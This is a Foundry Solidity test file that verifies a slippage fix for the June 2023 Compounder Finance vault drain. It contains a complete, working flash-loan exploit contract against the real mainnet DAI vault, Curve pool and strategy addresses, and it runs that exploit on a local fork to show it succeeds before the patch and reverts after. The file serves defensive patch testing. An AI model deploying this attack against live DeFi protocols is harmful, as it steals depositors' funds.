// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the Compounder Finance (June 2023) cVault_DAI drain.
//
// The fix (patch/fix.diff): StrategyDAICurve.deposit() adds its yDAI to the Curve y-pool
// with a minimum mint of 99% of the deposit's value at the pool's virtual price,
// instead of `add_liquidity([_y,0,0,0], 0)`. The patched runtime in
// patch/runtime/<address>.hex is the patched source (patch/src/StrategyDAICurve.sol)
// compiled with the on-chain contract's exact compiler settings; it is built by
// crypto-training's scripts/build-poc-patch.mjs and is the same code the EVM Playground
// runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2023-06-CompounderFinance_exp --match-path test/CompounderFinance_patch.sol -vv

interface IERC20Min {
    function balanceOf(address owner) external view returns (uint256);
    function approve(address spender, uint256 value) external returns (bool);
    function transfer(address to, uint256 value) external returns (bool);
    function totalSupply() external view returns (uint256);
}

interface IcVault {
    function balanceOf(address owner) external view returns (uint256);
    function totalSupply() external view returns (uint256);
    function balance() external view returns (uint256);
    function deposit(uint256 _amount, bool _autoStakeInStakingPool) external;
    function withdraw(uint256 _shares, bool _autoWithdrawInStakingPool) external;
    function earn() external;
}

interface IyToken {
    function balanceOf(address owner) external view returns (uint256);
    function approve(address spender, uint256 value) external returns (bool);
    function deposit(uint256 _amount) external;
    function withdraw(uint256 _shares) external;
    function getPricePerFullShare() external view returns (uint256);
}

interface ICurveY {
    function exchange(int128 i, int128 j, uint256 dx, uint256 min_dy) external;
    function get_virtual_price() external view returns (uint256);
}

interface IStrategy {
    function deposit() external;
    function balanceOf() external view returns (uint256);
    function balanceOfWant() external view returns (uint256);
    function balanceOfYYCRV() external view returns (uint256);
}

interface IController {
    function earn(address _token, uint256 _amount) external;
}

interface IUniV3Flash {
    function flash(address recipient, uint256 amount0, uint256 amount1, bytes calldata data) external;
}

IERC20Min constant DAI = IERC20Min(0x6B175474E89094C44Da98b954EedeAC495271d0F);
IcVault constant CDAI = IcVault(0x2381742592ab54dC2e89f193AF682D914A8b24C1);
IyToken constant YDAI = IyToken(0x16de59092dAE5CcF4A1E6439D611fd0653f0Bd01);
IERC20Min constant YUSDC = IERC20Min(0xd6aD7a6750A7593E092a9B218d66C0A814a3436e);
IERC20Min constant YUSDT = IERC20Min(0x83f798e925BcD4017Eb265844FDDAbb448f1707D);
IERC20Min constant YTUSD = IERC20Min(0x73a052500105205d34Daf004eAb301916DA8190f);
IUniV3Flash constant DAI_USDC_POOL = IUniV3Flash(0x5777d92f208679DB4b9778590Fa3CAB3aC9e2168);
ICurveY constant CURVE_Y = ICurveY(0x45F783CCE6B7FF23B2ab2D70e416cdb7D6055f51);
address constant CONTROLLER = 0x0b283B107F70d23250f882fbfe7216C38abBd7cA;
IStrategy constant STRATEGY = IStrategy(0xaf274e912243b19B882f02d731dacd7CD13072D0);

/// The DeFiHackLabs attack from test/CompounderFinance_exp.sol (run inline there),
/// moved into its own contract so it can run against both versions. Calls and
/// constants are the PoC's, verbatim (same as the Playground's synthetic exploit).
contract CompounderAttacker {
    function run() external {
        DAI_USDC_POOL.flash(address(this), 1_239_990 * 1e18, 0, "");
    }

    function uniswapV3FlashCallback(uint256 fee0, uint256, bytes calldata) external {
        DAI.approve(address(YDAI), type(uint256).max);
        DAI.approve(address(CDAI), type(uint256).max);
        YDAI.approve(address(CURVE_Y), type(uint256).max);
        YUSDC.approve(address(CURVE_Y), type(uint256).max);
        YUSDT.approve(address(CURVE_Y), type(uint256).max);
        YTUSD.approve(address(CURVE_Y), type(uint256).max);

        CDAI.deposit(200_000 * 1e18, false);
        YDAI.deposit(1_000_000 * 1e18);

        CURVE_Y.exchange(0, 1, 50_000 * 1e18, 0);
        CURVE_Y.exchange(0, 3, 160_000 * 1e18, 0);
        CURVE_Y.exchange(0, 2, YDAI.balanceOf(address(this)), 0);

        DAI.transfer(address(STRATEGY), DAI.balanceOf(address(this)));
        CDAI.withdraw(CDAI.balanceOf(address(this)), false);
        STRATEGY.deposit();

        CURVE_Y.exchange(1, 0, YUSDC.balanceOf(address(this)), 0);
        CURVE_Y.exchange(2, 0, YUSDT.balanceOf(address(this)), 0);
        CURVE_Y.exchange(3, 0, YTUSD.balanceOf(address(this)), 0);

        YDAI.withdraw(YDAI.balanceOf(address(this)));

        DAI.transfer(address(DAI_USDC_POOL), 1_239_990 * 1e18 + fee0);
    }
}

contract CompounderFinancePatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0xaf274e912243b19b882f02d731dacd7cd13072d0.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", 17_426_064);
        vm.label(address(DAI), "DAI");
        vm.label(address(CDAI), "cVault_DAI");
        vm.label(address(YDAI), "yDAI");
        vm.label(address(CURVE_Y), "CurveY");
        vm.label(address(STRATEGY), "StrategyDAICurve");
        vm.label(address(DAI_USDC_POOL), "DAIUSDCPool");
    }

    function _applyPatch() internal {
        vm.etch(address(STRATEGY), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// Value the vault's existing (honest) depositors hold: vault DAI + strategy value.
    function _vaultValue() internal view returns (uint256) {
        return CDAI.balance();
    }

    /// Control: the unpatched strategy lets the attack take the honest depositors' DAI.
    function test_vulnerable_exploitDrainsVault() public {
        uint256 vaultBefore = _vaultValue();
        uint256 supplyBefore = CDAI.totalSupply();
        CompounderAttacker attacker = new CompounderAttacker();
        attacker.run();

        uint256 profit = DAI.balanceOf(address(attacker));
        uint256 vaultAfter = _vaultValue();
        emit log_named_decimal_uint("vulnerable: attacker DAI profit", profit, 18);
        emit log_named_decimal_uint("vulnerable: vault balance() before", vaultBefore, 18);
        emit log_named_decimal_uint("vulnerable: vault balance() after", vaultAfter, 18);
        emit log_named_decimal_uint("vulnerable: strategy yyCRV", STRATEGY.balanceOfYYCRV(), 18);
        assertGt(profit, 27_000 ether, "attacker profits");
        assertEq(CDAI.totalSupply(), supplyBefore, "only the honest shares remain");
        assertLt(vaultAfter, vaultBefore / 5, "honest depositors lose most of their DAI");
    }

    /// Patched: the strategy's deposit() refuses the skewed pool; the whole attack reverts.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 vaultBefore = _vaultValue();
        uint256 vaultDaiBefore = DAI.balanceOf(address(CDAI));
        uint256 supplyBefore = CDAI.totalSupply();
        CompounderAttacker attacker = new CompounderAttacker();

        vm.expectRevert(bytes("Slippage screwed you"));
        attacker.run();

        emit log_named_decimal_uint("patched: attacker DAI", DAI.balanceOf(address(attacker)), 18);
        emit log_named_decimal_uint("patched: vault balance()", _vaultValue(), 18);
        assertEq(DAI.balanceOf(address(attacker)), 0, "attacker gains nothing");
        assertEq(_vaultValue(), vaultBefore, "vault value unchanged");
        assertEq(DAI.balanceOf(address(CDAI)), vaultDaiBefore, "vault DAI unchanged");
        assertEq(CDAI.totalSupply(), supplyBefore, "no shares minted or burned");
        assertEq(STRATEGY.balanceOf(), 0, "strategy untouched");
    }

    /// The patch keeps the strategy working: an honest deposit -> earn -> withdraw cycle
    /// puts the vault's DAI into the y-pool (well above the 99% floor) and pays it back.
    function test_patched_depositEarnWithdrawStillWork() public {
        _applyPatch();
        address alice = makeAddr("alice");
        deal(address(DAI), alice, 10_000 ether);

        vm.startPrank(alice);
        DAI.approve(address(CDAI), type(uint256).max);
        CDAI.deposit(10_000 ether, false);
        vm.stopPrank();
        uint256 shares = CDAI.balanceOf(alice);
        assertGt(shares, 0, "shares minted");

        // earn(): the vault hands its spare DAI to the controller, and the controller
        // forwards it to the strategy and calls deposit(). The fork dump does not hold the
        // vault's `min` slot (available() reads 0 here), so the test makes earn()'s two
        // calls itself with the vault's 95% default.
        uint256 sent = (DAI.balanceOf(address(CDAI)) * 9500) / 10000;
        vm.prank(address(CDAI));
        DAI.transfer(CONTROLLER, sent);
        IController(CONTROLLER).earn(address(DAI), sent);

        uint256 stratValue = STRATEGY.balanceOf();
        emit log_named_decimal_uint("patched: DAI sent to the strategy", sent, 18);
        emit log_named_decimal_uint("patched: strategy balanceOf() after deposit()", stratValue, 18);
        assertGt(STRATEGY.balanceOfYYCRV(), 0, "strategy holds yyCRV");
        assertEq(STRATEGY.balanceOfWant(), 0, "all DAI went into the pool");
        assertGe(stratValue, (sent * 99) / 100, "deposit kept >= 99% of its value");

        vm.prank(alice);
        CDAI.withdraw(shares, false);
        emit log_named_decimal_uint("patched: alice DAI back", DAI.balanceOf(alice), 18);
        assertGe(DAI.balanceOf(alice), 9_900 ether, "alice gets her deposit back (<1% Curve/yToken cost)");
    }
}
